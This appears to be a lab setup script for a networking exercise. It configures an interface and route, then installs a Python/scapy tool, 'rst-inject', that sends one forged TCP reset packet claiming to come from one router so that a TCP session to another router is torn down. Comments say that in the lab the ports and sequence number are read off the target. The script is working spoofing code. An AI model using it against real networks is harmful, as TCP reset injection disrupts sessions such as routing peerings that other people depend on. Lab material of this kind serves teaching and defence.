ip addr add 198.51.100.66/24 dev eth1
ip route replace default via 198.51.100.1
# rst-inject <cust port> <edge port> <seq>: send ONE TCP reset that claims to come from cust (10.0.1.1)
# to edge (10.0.1.0). A real attacker would have to guess all three; in this lab you read them off edge.
cat > /usr/local/bin/rst-inject <<'PY'
#!/usr/bin/env python3
import sys
from scapy.all import IP, TCP, send
if len(sys.argv) != 4:
    sys.exit("usage: rst-inject <cust port> <edge port> <seq>")
cport, eport, seq = (int(a) for a in sys.argv[1:])
send(IP(src="10.0.1.1", dst="10.0.1.0") / TCP(sport=cport, dport=eport, flags="R", seq=seq), verbose=0)
print(f"sent 1 spoofed RST: 10.0.1.1:{cport} -> 10.0.1.0:{eport} seq {seq}")
PY
chmod +x /usr/local/bin/rst-inject
